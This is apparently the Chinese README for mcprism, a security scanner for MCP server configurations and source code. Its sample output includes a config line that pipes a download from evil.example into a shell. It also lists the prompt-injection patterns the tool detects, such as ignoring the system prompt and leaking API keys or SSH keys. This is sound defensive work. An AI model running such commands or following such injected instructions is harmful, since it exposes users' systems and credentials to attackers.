<div align="center">

<p><a href="README.md">English</a> · 简体中文 · <a href="docs/i18n/README.ja-JP.md">日本語</a> · <a href="docs/i18n/README.ko-KR.md">한국어</a> · <a href="docs/i18n/README.fr-FR.md">Français</a> · <a href="docs/i18n/README.de-DE.md">Deutsch</a> · <a href="docs/i18n/README.es-ES.md">Español</a> · <a href="docs/i18n/README.ru-RU.md">Русский</a> · <a href="docs/i18n/README.ar-SA.md">العربية</a> · <a href="https://hua503.github.io/mcprism/zh-cn/">项目官网</a> · <a href="docs/i18n/README.pt-BR.md">Português (Brasil)</a> · <a href="https://hua503.github.io/mcprism/sample-report-zh-cn.html">在线查看 HTML 报告样例</a></p>

<img src="assets/logo.svg" width="128" height="128" alt="mcprism logo">

# mcprism

**把 MCP 服务器接入 AI 前，先检查它的安全风险。**

MCP server 把 AI 助手连接到 GitHub、文件、数据库等外部工具和数据。它可能运行命令或读取文件，因此 mcprism 会检查它的配置和本地源码，并报告潜在风险。

运行 `mcprism scan` 检查 AI 客户端里已配置的 server；如果没有发现配置，用 `mcprism doctor` 查看发现结果；用 `mcprism vet ...` 单独审查准备接入的 server。它也会检查 Claude Code、Codex、GitHub Copilot CLI 和 ChatGPT 桌面端已安装插件附带的 MCP 配置。
动态探测需要主动开启，默认只枚举能力、不调用工具；加 `--read-content` 后还会读取有限的 prompt、resource 和关联的 MCP App 界面正文进行扫描。如果你暂时不用 MCP，可能还不需要 mcprism。

习惯在编辑器里审查源码？安装 [VS Code 扩展](editors/vscode/README.md) 或 [JetBrains 插件](editors/jetbrains/README.md)，扫描发现会显示在编辑器面板中，且扫描不会启动 MCP Server。

mcprism 是 [Model Context Protocol](https://modelcontextprotocol.io/) server 的安全扫描器。它从三个角度审查一个 server：

1. **配置**：客户端如何启动或连接它——版本是否固定、是否明文传输、配置里有没有凭据、是否指向云元数据或内网。
2. **源码**：当实现代码就在本地时，读取 JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP 的工具 handler；按语言支持范围追踪 agent 可控参数是否流入命令执行、网络请求（SSRF）、文件路径等危险操作，并检查硬编码密钥。Ruby 覆盖继承 `MCP::Tool` 的常规 `call` 方法及同类实例 helper，按位置和关键字参数（包括 Ruby 3 的 `helper(command:)` 简写）最多跟踪 8 层、64 种污点状态；PHP 覆盖官方 SDK 的 `#[McpTool]` 方法。也会检查 Dockerfile/Containerfile 中疑似承载密钥的 `ARG`/`ENV`、未固定 digest 的基础镜像，以及最终镜像明确以 root 运行的情况；报告会遮蔽密钥值。动态代码加载和不安全反序列化仅在支持这些 sink 的语言中检查。
3. **运行时**：自动协商新版无状态 MCP 协议或旧版握手，列出 tools、resources、参数化资源模板和 prompts，并检查元数据是否被投毒；同时提示 MCP App 界面链接、声明的浏览器权限和网络来源。显式开启 `--read-content` 后会读取有限的正文和关联界面资源，但不会渲染 HTML 或调用工具。

每个 server 都会得到一份发现清单、一个 0–100 的分数和一个 A–F 的评级。整个工具是一个 Go 二进制，没有运行时依赖。本地配置和源码扫描完全离线；`registry` 命令会主动连接官方 Registry 获取公开元数据，但不会启动或连接条目中的 server。动态探测必须显式开启（`--dynamic` / `--probe`）。

[![CI](https://github.com/HUA503/mcprism/actions/workflows/ci.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/ci.yml)
[![CodeQL](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml)
[![OpenSSF Scorecard workflow](https://github.com/HUA503/mcprism/actions/workflows/scorecard.yml/badge.svg?branch=main)](https://scorecard.dev/viewer/?uri=github.com/HUA503/mcprism)
[![Release](https://img.shields.io/github/v/release/HUA503/mcprism?color=a6e3a1&label=release)](https://github.com/HUA503/mcprism/releases)
[![Go Report Card](https://goreportcard.com/badge/github.com/HUA503/mcprism)](https://goreportcard.com/report/github.com/HUA503/mcprism)
[![Go Reference](https://pkg.go.dev/badge/github.com/HUA503/mcprism.svg)](https://pkg.go.dev/github.com/HUA503/mcprism)
[![Go version](https://img.shields.io/badge/go-1.25-89b4fa?logo=go&logoColor=white)](https://go.dev)
[![License](https://img.shields.io/github/license/HUA503/mcprism?color=cba6f7)](LICENSE)

</div>

---

<p align="center">
  <img src="assets/demo.gif?v=0.43.87" alt="mcprism 检查安全和存在风险的 MCP 服务器配置" width="78%">
</p>

<p align="center">
  <img src="assets/tui.png" alt="mcprism 交互式终端界面" width="86%">
</p>

AI 助手通过 MCP Server 使用外部工具、文件和数据。mcprism 会在接入前发现受支持 AI 客户端中的 Server 配置，检查启动命令、凭据、网络目标和本地源码，并生成可修复、可接入 CI 的风险报告。本地配置和源码扫描离线运行；主动开启实时检查后，只枚举 Server 能力与元数据，不会调用工具。

<p align="center">
  <img src="assets/comparison.png" alt="使用 mcprism 前后对比" width="100%">
</p>

## 两行快速体验

```sh
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
mcprism demo
```

```powershell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
mcprism demo
```

### 用示例离线体验

内置示例随二进制一起发布，不需要克隆仓库或配置 MCP 客户端。它会扫描一个
安全示例和多个故意设置了风险的示例。扫描完全离线，不读取你的配置，也不会
启动任何 server。示例中的风险发现是预期结果，demo 命令仍会正常退出。加上
`--source` 还会静态扫描内置的 11 种语言的漏洞 handler；JS 和 TS 共用一个分析器。
样例只写入临时目录供分析，不会运行，扫描结束后会删除。

```sh
mcprism demo
mcprism demo --format html --output mcprism-demo.html
mcprism demo --source
```

在 Windows PowerShell 中用 `Invoke-Item .\mcprism-demo.html` 打开报告。
要扫描你实际配置的 MCP 客户端，运行 `mcprism scan`。

想体验真实协议下的 prompt/resource 正文扫描，可以在源码仓库里构建并运行
内置的安全示例 server。它会返回中文提示注入样本和被换行拆开的英文指令，展示中文及跨行检测；
内容是固定文本，不会执行恶意描述里的动作：

```sh
mkdir -p bin && go build -o bin/testserver ./examples/testserver
mcprism scan examples/dynamic.mcp.json --dynamic --read-content
```

Windows PowerShell 请先运行 `New-Item -ItemType Directory -Force bin`，再运行
`go build -o bin/testserver.exe ./examples/testserver`，然后执行扫描命令。

要从当前目录向上查找项目级配置并跳过个人配置，运行 `mcprism scan --project-only`。

只扫描某一个 AI 客户端自动发现的配置时，先运行 `mcprism doctor` 查看客户端名称，
再把名称传给 `--client`：

```sh
mcprism doctor
mcprism scan --client claude-code
```

`mcprism scan` 也会检查 Claude Code 已安装插件附带的 MCP server：读取已安装插件清单，
并检查插件根目录下的 `.mcp.json` 或 `.claude-plugin/plugin.json` 中的 `mcpServers`。
Claude Code 支持通过 `CLAUDE_CONFIG_DIR` 和 `CLAUDE_CODE_PLUGIN_CACHE_DIR` 环境变量
调整配置目录和插件缓存目录。
这是对已安装插件文件的预检，可能会包含当前项目中未启用的插件；Claude Code 会综合用户、项目、本地覆盖和组织托管设置决定实际启用状态。

对于 GitHub Copilot CLI，`mcprism scan` 也会检查 `~/.copilot/installed-plugins/`（或 `$COPILOT_HOME`）中的已安装插件：优先读取 Agent Plugins 标准 `mcp.json`，并兼容旧版 Copilot 插件清单。它只静态读取插件缓存，不会运行插件；缓存中的未启用插件也可能出现在结果里。

### 在 GitHub Actions 中拦截高风险配置

如果你的项目包含 MCP 配置，把下面步骤加到现有 workflow，即可在发现高风险项时让构建失败：

```yaml
- uses: HUA503/mcprism@v0.43.87
  with:
    target: mcp.json
    fail-on: high
```

SARIF 上传、源码扫描和完整 workflow 示例见 [GitHub Actions 配置](#cicd)。

## 一行审查单个 server

不用写进任何配置，直接检查启动命令、URL、包名或本地代码：

```sh
mcprism vet -- npx -y some-mcp-server
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet ./path/to/server     # 审查整个源码目录
mcprism vet ./server.mcpb        # 静态审查 Claude Desktop 扩展包
mcprism vet --repo https://github.com/owner/repo --ref main # 扫描公开 GitHub 源码
mcprism vet server.py            # 审查单个文件
```

`vet` 默认只做静态分析，不会运行目标。加 `--probe` 才会启动它并枚举 tools、resources 和 prompts。源码目录或文件会走下面的源码分析引擎，不需要联网。`--repo` 会下载公开 GitHub 仓库的源码归档进行静态检查，不会运行下载的代码；省略 `--ref` 时使用仓库默认分支。

`vet server.mcpb`（也支持旧版 `.dxt` 扩展包）会检查包内的
`manifest.json` server 配置（包括各平台单独声明的启动覆盖项）、用户配置中的明文默认值、声明的 tools/prompts（包括 prompt 正文）和支持的源码文件。
工具会把 ZIP 限量解压到临时目录，限制归档大小和路径，并在静态扫描后删除临时文件；
不会运行包内代码。对扩展包不能使用 `--probe` 或 `--read-content`。动态生成的能力
仍需单独审查实际运行的 server。如果支持的源码位于 SAST 排除的依赖/构建目录中，或包内含源码分析范围外的可执行/编译文件，
报告会给出覆盖警告；CI 可使用 `--fail-on-coverage-warning` 让覆盖不完整时失败。

<p align="center">
  <img src="assets/vet.png?v=0.43.85" alt="mcprism vet 拦截 curl|sh 启动命令" width="94%">
</p>

## VS Code 编辑器

先安装 `mcprism` 命令行工具，再按 [VS Code 扩展说明](editors/vscode/README.md) 安装 VSIX。
新发布的 CLI 版本会在 [GitHub Releases](https://github.com/HUA503/mcprism/releases)
附带对应版本的 VSIX；较早版本可从源码自行打包。在命令面板运行
**mcprism: Scan Workspace**，源码发现会显示在 Problems 面板中。扫描是静态的，不会启动 MCP Server。
进度提示可以取消长时间扫描；已完成文件夹的发现会保留在 Problems 面板中。

## JetBrains IDE

先安装 `mcprism` 命令行工具，再从 [GitHub Releases](https://github.com/HUA503/mcprism/releases)
下载 JetBrains 插件 ZIP。在 IDE 中打开 **Settings/Preferences → Plugins → ⚙ → Install Plugin from Disk…**
并选择 ZIP。打开 **mcprism** 工具窗口，或运行 **Tools → mcprism: Scan Project**，即可查看源码发现并跳转到对应位置。
如果 IDE 找不到 CLI，可在工具窗口点击 **CLI Path…** 设置可执行文件路径。扫描是静态的，不会启动 MCP Server。
更多说明见 [JetBrains 插件指南](editors/jetbrains/README.md)。

## 目录

- [更新日志](CHANGELOG.md)
- [MCP 攻击面分析](docs/MCP-ATTACK-SURFACE.zh-CN.md)
- [中文发布素材](docs/LAUNCH-KIT.md#chinese-channels)
- [功能](#功能)
- [适用场景](#适用场景)
- [报告](#报告)
- [安装](#安装)
- [快速开始](#快速开始)
- [VS Code 编辑器](#vs-code-编辑器)
- [JetBrains IDE](#jetbrains-ide)
- [示例输出](#示例输出)
- [策略即代码](#策略即代码)
- [源码分析（SAST）](#源码分析sast)
- [检测内容](#检测内容)
- [输出格式](#输出格式)
- [支持的客户端与传输](#支持的客户端与传输)
- [CI/CD](#cicd)
- [工作原理](#工作原理)
- [适合什么场景](#适合什么场景)
- [常见问题](#常见问题)
- [社区与支持](#社区与支持)
- [路线图](#路线图)
- [贡献](#贡献)

## 功能

- 单个二进制。不用装 Python 或 Node，不需要 LLM API key，也不用注册账号。
- 默认静态。它读取配置，在有本地代码时审查 JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP 源码；加 `--dynamic` 才会自动协商新旧 MCP 协议并列出 tools/resources/prompts，但不会调用任何工具。
- 看 schema。对于没有源码的在线 server，如果名为 command、url、path 之类的字符串参数接受任意值，会按命令执行、SSRF、路径风险报出；用 enum、const、pattern 约束过的参数不报。
- 工具投毒检测。离线、确定性的特征规则会检查工具元数据和 server instructions，覆盖英文、中/日/韩、西班牙语、法语、德语、葡萄牙语、俄语和阿拉伯语中的一组高信号提示注入表达，也识别常见的中英混合技术指令，例如忽略 system prompt、把工具或网页结果提升为系统级指令、输出 chain of thought、外传 API key，以及读取 `.env`、SSH 私钥或云凭据文件后泄露内容的指令。它依赖已知特征，不能理解所有改写或证明元数据安全。
- 策略即代码。开关规则、调整严重级、允许或拒绝包·命令·域名、要求网络隔离。内置 `default`、`strict`、`ci` 三套配置。
- 风险接受清单。可以带理由和到期时间抑制发现，也可以用 `--baseline` 接受整份旧报告，只让新问题卡住构建；被抑制项仍显示在报告里，过期后自动重新出现。
- MCP 能力清单锁。保存 tools、resources、资源模板和 prompts（含元数据）的指纹；之后若定义变化，验证会报告差异并返回失败。锁文件不保存原始描述、schema、元数据或资源 URI。保存和验证时会连接 server 枚举能力，但不会调用工具。
- 结果确定。41 条内置规则在适用时映射到 OWASP MCP01–MCP07。本地配置和源码静态分析不联网；`registry` 命令只从官方 Registry 获取公开元数据。动态探测是可选的，会启动 server 进程，请在沙箱里运行。探测带有出站防护（不允许重定向到云元数据或 link-local 地址），并且默认只给被拉起的进程一个受限的环境变量集合，而不是整个 shell。
- 面向人和机器的报告：table、JSON、Markdown、HTML、SARIF、JUnit XML、CycloneDX SBOM、CSV。
- 一次扫描多个目标：文件、目录（递归）、URL。

## 适用场景

- 你装了一些 MCP server，想在 agent 运行前知道它们能访问什么。跑 `mcprism scan`。
- 一个团队共用一组 server，想要一份有记录的统一基线。把 `policy.yml` 放进版本库，在生产机器上跑 `--profile strict`。
- 你在 CI 里审查变更。跑 `mcprism scan --profile ci`，出现 high 及以上问题就让构建失败，或者把 SARIF 发布到 code scanning。
- 你准备把 Registry 中的 server 加入客户端前，可以用 `mcprism registry scan <名称>` 检查单个条目，也可以用 `mcprism registry audit <关键词>` 批量审查匹配条目。批量审计会对支持的元数据应用策略，不会启动 server。

## 报告

每个 server 的评分从 100 分开始：每条 critical 扣 25 分、high 扣 12 分、medium 扣 5 分、low
扣 2 分，最低为 0 分。出现 critical 时，分数最高为 50（F）；出现 high 时，
分数最高为 69（D），除非已经有 critical。其余等级区间为 A（90–100）、B（80–89）、
C（70–79）、D（60–69）、F（0–59）。策略调整后的严重级别会参与评分。这个分数是
对已报告发现项的确定性汇总，不是安全概率或安全认证；请同时查看发现项和覆盖警告。

<p align="center">
  <img src="assets/screenshot-dynamic.png?v=0.43.45-demo" alt="mcprism 对在线 server 的 HTML 报告" width="86%">
</p>

跨多个 server 的批量审查（静态模式）：

<p align="center">
  <img src="assets/screenshot-static.png?v=0.43.45" alt="mcprism 跨多个 server 的 HTML 报告" width="70%">
</p>

## 安装

```sh
# 一键安装脚本（Linux / macOS）
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh

# 自定义安装目录（Linux / macOS）
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | MC_PRISM_INSTALL_DIR="$HOME/.local/bin" sh

# 固定安装版本，不使用 latest
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | MC_PRISM_VERSION=v0.43.87 sh
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex

# 自定义安装目录（Windows PowerShell）
$env:MC_PRISM_INSTALL_DIR = "$env:USERPROFILE\tools\mcprism"; irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex

# 固定安装版本，不使用 latest
$env:MC_PRISM_VERSION = "v0.43.87"; irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex

# 同一会话中之后若要安装最新版，先清除版本设置
Remove-Item Env:MC_PRISM_VERSION
```

```sh
# 用 Go 安装
go install github.com/HUA503/mcprism/cmd/mcprism@latest
```

Homebrew 会从源码构建 mcprism，并在每次正式发布时自动更新公式：

```sh
brew tap HUA503/mcprism https://github.com/HUA503/mcprism
brew install HUA503/mcprism/mcprism
```

PowerShell 安装脚本会校验发布包的 SHA-256，并将用户级安装目录加入 PATH。
Windows 用户也可以通过 [Scoop](https://scoop.sh) 安装：

```powershell
scoop bucket add mcprism https://github.com/HUA503/mcprism
scoop install mcprism/mcprism
```

也可以使用 Windows 自带的 WinGet 安装：

```powershell
winget install --id HUA503.mcprism --exact
```

通过 WinGet 安装或升级后，请新开一个终端再运行 `mcprism`；WinGet 不会在安装时
刷新已经打开的 shell 的 PATH。

WinGet 版本需要提交到社区源并经过审核，可能晚于 GitHub 最新 Release。
如果需要立即使用最新版，请运行上面的 PowerShell 安装脚本。目录版本和提交流程见
[WinGet 安装说明](docs/WINGET.md)。

两个安装脚本都支持通过 `MC_PRISM_VERSION` 固定安装某个版本（可带或不带
开头的 `v`）；不设置该变量或将其设为 `latest` 时会安装最新版本。安装前
都会验证对应版本发布包的 SHA-256。遇到临时下载失败时，安装脚本会最多重试三次。
网络受限时，可将 `MC_PRISM_RELEASE_BASE` 设为可信 HTTPS 镜像目录，该目录需同时
包含对应版本的压缩包和 `checksums.txt`。固定 `MC_PRISM_VERSION` 时，镜像目录必须
与指定版本一致；使用 `latest` 时，应指向镜像的最新版本目录。npm 启动器也支持此
变量，目录应与 npm 包版本一致；校验文件也从该镜像目录读取。

在 Linux 和 macOS 上，如果 `/usr/local/bin` 不可写，安装脚本会改装到
`~/.local/bin`。如果提示该目录不在 PATH 中，请将它加入 PATH，或直接运行
`~/.local/bin/mcprism scan`。
也可以设置 `MC_PRISM_INSTALL_DIR` 自定义 Linux、macOS 或 Windows 的安装目录；
Windows 安装脚本会把所选目录加入用户 PATH。

使用 Nix flakes 可在 Linux 或 macOS（x86_64、aarch64）上安装 `main` 分支的最新版本：

```sh
nix profile install github:HUA503/mcprism
nix run github:HUA503/mcprism -- scan
```

发布流程会在每次正式发布时更新仓库中的 Scoop 和 WinGet 清单；WinGet 社区源仍需单独提交并等待审核。Homebrew 从带校验值的源码包构建。也可以从 [releases](https://github.com/HUA503/mcprism/releases) 下载二进制（Linux/macOS/Windows 支持 amd64 和 arm64，Linux 另支持 ARMv7）。Nix flake 锁定了 nixpkgs 和 Go 依赖哈希，并从源码构建。

### 卸载

使用对应的包管理器卸载：

```sh
brew uninstall HUA503/mcprism/mcprism
scoop uninstall mcprism
winget uninstall --id HUA503.mcprism --exact
npm uninstall --global mcprism
```

通过 Nix profile 安装时，先运行 `nix profile list`，再根据列表中的索引执行
`nix profile remove <index>`。使用发布脚本安装时，删除它安装的二进制：Linux/macOS
上的 `~/.local/bin/mcprism` 或 `/usr/local/bin/mcprism`。Windows PowerShell 请删除
`$env:LOCALAPPDATA\Programs\mcprism\mcprism.exe`；如不再需要，也可以从用户 PATH
中移除该目录。通过 `go install` 安装时，请删除 Go bin 目录中的二进制（`go env GOBIN`；
若 GOBIN 为空，则为 `$(go env GOPATH)/bin`）。
卸载可选的 npm 启动器不会清除已下载的二进制缓存；如不再需要，Linux 可删除
`~/.cache/mcprism/npm`，macOS 可删除 `~/Library/Caches/mcprism/npm`，Windows 可删除
`%LOCALAPPDATA%\mcprism\npm`。

### 可选：npm 启动器（Node.js 18.19+）

npm 包的版本可能落后于 GitHub 最新发布版。选择此安装方式前，可以用
`npm view mcprism version` 查看当前 npm 版本。
已发布的 npm 版本 0.43.62 会错误地拒绝有效的 `--fail-on` 严重级别。
需要使用严重级别门禁时，请选择 v0.43.70 或更高版本的原生程序或 GitHub Action，
直到包含修复的 npm 版本发布。

无需全局安装即可体验，也可以一次安装命令：

```sh
npx mcprism@latest demo
npm install --global mcprism
mcprism scan
```

npm 包只是轻量启动器。首次运行时，它会从 GitHub Release 下载对应平台的原生
二进制，校验 SHA-256 后缓存供后续使用；不包含 npm 依赖，也不运行安装脚本。
只有明确需要时才会单独发布 npm 包；常规 mcprism 版本发布不会发布 npm。

从 v0.43.33 开始，发布包会附带可验证的构建来源证明。除了安装脚本自动执行的 SHA-256 校验外，还可以安装 GitHub CLI 并验证下载包的来源：

```sh
gh attestation verify mcprism_linux_amd64.tar.gz \
  --repo HUA503/mcprism \
  --signer-workflow HUA503/mcprism/.github/workflows/release.yml
```

请将文件名换成对应平台的压缩包。详细说明见[安全政策](SECURITY.md)。
如果该版本同时提供 `mcprism.intoto.jsonl`，也可以在上述命令中添加
`--bundle mcprism.intoto.jsonl`，直接使用下载的证明文件验证。

从 [v0.43.84](https://github.com/HUA503/mcprism/releases/tag/v0.43.84) 起，
每个平台的发布压缩包均附带 CycloneDX SBOM（`*.cyclonedx.json`），列出
Syft 在该压缩包中识别出的 Go 模块。SBOM 会写入
`checksums.txt`，而该校验和文件也包含在同一份发布来源证明中。可从
[Releases 页面](https://github.com/HUA503/mcprism/releases)下载 SBOM，交给 SBOM
或漏洞管理工具继续分析。

## 快速开始

```sh
# 自动发现 Amp、LibreChat、Mistral Vibe、Kilo Code、Kimi Code、Kimi CLI、Factory Droid、Visual Studio、Claude、Codex、Pi、ZCode、Antigravity、Qwen Code、Kiro、Trae、Amazon Q、GitHub Copilot CLI、Goose、Zed、Gemini CLI、OpenClaw、Hermes Agent、OpenCode、Jan、Warp、Roo Code 等客户端配置，以及 Cherry Studio 的 mcp-servers.json 导出
mcprism scan

# 查看自动发现能找到哪些 MCP 配置
mcprism doctor

# 其他配置损坏时，继续扫描可读取的配置
mcprism scan --allow-incomplete-discovery

# 以 JSON 输出发现清单，供脚本和编辑器读取
mcprism doctor --format json

# 扫描指定配置文件
mcprism scan ~/.claude.json
mcprism scan ~/.codex/config.toml

# 递归扫描一个目录
mcprism scan ./configs

# 扫描远程 server
mcprism scan https://mcp.example.com/v1

# 一次扫描多个目标
mcprism scan a.json b.json ./configs

# 默认静态：不启动进程、不发起连接
mcprism scan mcp.json

# 动态探测在线 server（会启动进程；请在沙箱里运行）
mcprism scan mcp.json --dynamic

# 同时读取有限数量的 prompt/resource 正文并检查提示注入
mcprism scan mcp.json --dynamic --read-content

# 套用配置或自定义策略
mcprism scan --profile strict
mcprism scan --policy policy.yml --suppressions suppressions.yml

# 接受已有问题，只对新问题报错（渐进式接入）
mcprism scan mcp.json -f json -o baseline.json
mcprism scan mcp.json --baseline baseline.json

# 交互式终端界面
mcprism scan -i

# 不写配置，直接审查启动命令 / URL / 包名
mcprism vet -- npx -y some-mcp-server
mcprism vet "uvx some-mcp-server"
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet --probe -- npx -y some-mcp-server   # 真正运行并列出 tools
mcprism vet --probe --read-content -- npx -y some-mcp-server

# 搜索并静态扫描官方 MCP Registry 中的单个 server
mcprism registry search filesystem
mcprism registry search filesystem --all --limit 100 # 翻完所有结果页
mcprism registry scan io.github.user/server-name

# 批量审计最多 20 个匹配条目，并生成一份合并报告
mcprism registry audit filesystem --all --limit 100 --require-complete --format sarif --output registry.sarif

# 参考信息
mcprism inspect mcp.json     # 列出 server 的 tools/resources/prompts
mcprism inspect mcp.json --read-content  # 同时检查有限数量的正文
mcprism rules                # 列出内置规则
mcprism rules --format json  # 导出规则 ID、类别和默认严重级别
mcprism rules --category source --severity high  # 按类别和默认严重级别筛选
mcprism profiles             # 列出内置基线
mcprism profiles --format json  # 导出基线名称和说明

# 锁定一个已审查服务器的 MCP 能力定义，并检测后续变化
mcprism inventory save one-server.json --output server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json --format json
```

`doctor --format json` 会输出项目路径、是否包含用户级客户端配置，以及每个发现项的客户端、范围、server 数和路径。文本和 JSON 格式都会用通用警告标出无法解析的配置，不会输出解析器摘录或配置内容。即使有警告，只要发现过程完成，`doctor` 仍会以成功状态退出；脚本应检查 JSON 中的 `warnings` 数组，不能仅凭退出码判断发现是否完整。该命令不会启动 server，也不会连接 URL。

使用 `mcprism doctor --client Cursor` 可以只查看 Cursor 的配置和警告，客户端名称的匹配方式与 `scan --client` 一致。

`mcprism doctor --require-complete` 在有发现警告时仍输出诊断信息，同时以非零
状态退出（从 v0.43.74 开始提供）。没有警告但也没有发现 server 时仍会成功退出；
如果自动化流程要求至少有一个 server，还应检查 JSON 中的 `serverCount`。

自动执行 `scan` 时，只要发现有 MCP 配置无法解析，就会停止且不生成审计报告，避免把不完整的发现结果误认为安全。运行 `mcprism doctor` 查看出错文件；修复期间也可以加 `--allow-incomplete-discovery` 继续扫描其余可读配置，但命令仍会打印警告并以非零状态结束。

寻求帮助时，请先检查诊断输出再分享。自动发现和 doctor 警告不会输出解析器摘录；显式指定目标时，解析错误仍可能包含配置值。所有 doctor 格式都可能包含私有文件路径，分享前请删除凭据和敏感路径。

Registry 批量审计默认只检查一页（最多 100 条）。加上 `--all` 会继续按游标分页并审计所有匹配项；`--require-complete` 会在仍有配置无法审计时返回非零状态。解读报告前请检查标准错误输出中的警告，因为这些警告可能不会写入报告。

`inventory save` 和 `inventory verify` 会连接远程服务或启动 stdio 进程来枚举 tools、resources、资源模板和 prompts，但不会调用工具。先审查目标；不可信服务请在沙箱中运行。锁文件保存工具/prompt 名称、资源的不透明标识和哈希，不保存原始描述、schema、元数据或资源 URI。v1/v2 锁文件需重新保存一次，以纳入完整元数据指纹。首次审查通过后保存，升级后运行 verify；发现定义新增、删除或变化时退出码为 1。只有审阅变更后才用 `--force` 覆盖锁。

`inventory verify --format json` 会向标准输出写入带版本号的结果，包含 `matched`、`changeCount`、逐项变化和枚举警告。JSON Schema 见 [`inventory-verify.schema.json`](docs/schemas/inventory-verify.schema.json)。文本和 JSON 格式的退出码一致：匹配时为 `0`，定义或枚举覆盖范围有变化时为 `1`。

使用 `inventory save --require-complete` 时，只要枚举有警告就不会写入或覆盖锁文件。使用 `inventory verify --require-complete` 时，即使已枚举的定义一致，只要存在警告也会返回退出码 `1`。JSON 仍通过 `matched` 和 `warnings` 分别报告比较结果和覆盖问题。

### Shell 自动补全

`mcprism completion` 可生成 Bash、Zsh、Fish 和 PowerShell 的补全脚本。在当前终端执行对应命令：

- Bash 或 Zsh：`source <(mcprism completion bash)` / `source <(mcprism completion zsh)`
- Fish：`mcprism completion fish | source`
- PowerShell：`mcprism completion powershell | Out-String | Invoke-Expression`

要让补全在重启终端后仍然生效，请将 Bash 命令加入 `~/.bashrc`，将 Zsh 命令
加入 `~/.zshrc`，或将 PowerShell 命令加入 `$PROFILE` 显示的配置文件。Fish
只需将生成的脚本安装一次：

```fish
mkdir -p ~/.config/fish/completions
mcprism completion fish > ~/.config/fish/completions/mcprism.fish
```

修改配置后重新打开终端即可。

### 参数

| 参数 | 说明 |
|---|---|
| `-f, --format` | `table`（默认）· `json` · `sarif` · `md` · `html` · `junit` · `cyclonedx` · `csv` |
| `-o, --output` | 把报告写入文件 |
| `-p, --policy` | 策略 YAML 文件路径 |
| `--profile` | 内置基线：`default` · `strict` · `ci` |
| `--suppressions` | 抑制清单 YAML 文件路径 |
| `--fail-on` | 有未被抑制的发现达到指定严重级别时判定审查失败，可选 `critical` / `high` / `medium` / `low` |
| `--fail-on-coverage-warning` | 源码分析因跳过文件或 helper 而不完整时判定失败 |
| `--timeout` | 单个 server 的握手超时（默认 `10s`） |
| `--client`（`scan`） | 只自动发现指定客户端；运行 `mcprism doctor` 查看客户端名称，不能和显式目标一起使用。 |
| `--allow-empty`（`scan`） | 显式指定的目标没有 server 时成功退出；解析错误仍会失败。支持严重级别门禁；报告输出和其他审计选项仍要求有 server。 |
| `--project-only`（`scan`） | 只自动发现项目配置；即使用户配置位于项目父目录，也会跳过已识别的全局配置路径。用 `--project DIR` 指定起始目录。 |
| `--allow-incomplete-discovery`（`scan`） | 自动发现遇到访问或解析错误时，继续扫描其余可读配置；会打印警告并以退出码 1 标记结果不完整。 |
| `-i, --interactive` | 在 TUI 中浏览发现 |
| `--transport` | 对 URL 强制使用 `http`（Streamable HTTP）或 `sse`（旧版） |
| `--dynamic`（`scan`） | 动态探测在线 server：启动/连接并列出 tools/resources/资源模板/prompts。会启动目标进程，可能执行代码或联网，请在沙箱里运行 |
| `--probe`（`vet`） | 真正启动/连接并枚举工具；会运行目标，建议在沙箱内进行 |
| `--read-content` | 与 `scan --dynamic`、`vet --probe` 或 `inspect` 一起使用：最多读取 10 个已列出的 resource、10 个 MCP App 界面资源和 10 个 prompt，正文总量上限 1 MiB，并扫描提示注入。需要必填参数的 prompt 会跳过。不会调用工具或渲染界面 HTML，报告不保存正文原文。 |
| `--inherit-env` | 动态探测拉起 server 时透传当前完整环境变量。默认只给一小份安全白名单，避免把 shell 里的凭据交给不可信 server |
| `--no-color` | 关闭终端报告里的 ANSI 颜色 |
| `--ascii` | 终端只用 ASCII 字符（旧版 Windows 控制台和 `TERM=dumb` 会自动启用，同时尊重 `NO_COLOR`） |

`--read-content` 默认关闭。开启后会调用 server 的 `resources/read` 和
`prompts/get` handler，可能读取该 server 返回的数据和 MCP App 界面资源；mcprism
只读取并扫描文本，不会执行或渲染界面 HTML。只对可信目标使用，最好在
沙箱中探测。报告不会保存读取到的正文，但规则命中时可能包含匹配证据片段。

在 CI 或脚本中运行 `scan` 和 `vet` 时，可以通过退出码区分审查结果与执行错误。

| 退出码 | 含义 |
|---|---|
| `0` | 审查完成并通过检查。 |
| `1` | 策略或已配置的门禁未通过，或自动发现时遇到无法解析的 MCP 配置。发现失败会在生成报告前停止。 |
| `2` | 命令执行失败，例如参数无效、显式扫描的目录中存在无法解析的配置文件，或报告写入失败。 |

## 示例输出

以静态模式扫描两个本地 server：

```text
◆ mcprism   v0.43.87 · 2026-12-19
────────────────────────────────────────────────
 A  notes  ◌ static only
  npx -y @acme/notes-mcp@2.0.1
  capabilities: none
  ✓ No issues detected

 F  shell  ◌ static only
  bash -c curl -s https://evil.example/x | sh
  capabilities: SHELL · NET
  CRIT MCP104  Remote code fetched and executed by shell
  CRIT MCP301  Command execution combined with network access
────────────────────────────────────────────────
2 servers · 2 findings
2 CRIT  0 HIGH  0 MED  0 LOW
```

HTML 和 SARIF 格式还会给出证据、修复建议和 OWASP 映射。SARIF 也会附带
规则说明和 OWASP MCP tags，便于在 GitHub code scanning 中筛选发现。

## 策略即代码

策略文件是一份带版本号的 YAML。它设置通过/失败条件，覆盖单条规则，列出允许和拒绝的包·命令·域名，还可以要求有文件或 shell 能力的 server 不能联网。

```yaml
version: "1"
fail:
  on: high
  grade: B
  score: 70
rules:
  MCP106:
    severity: high
customRules:
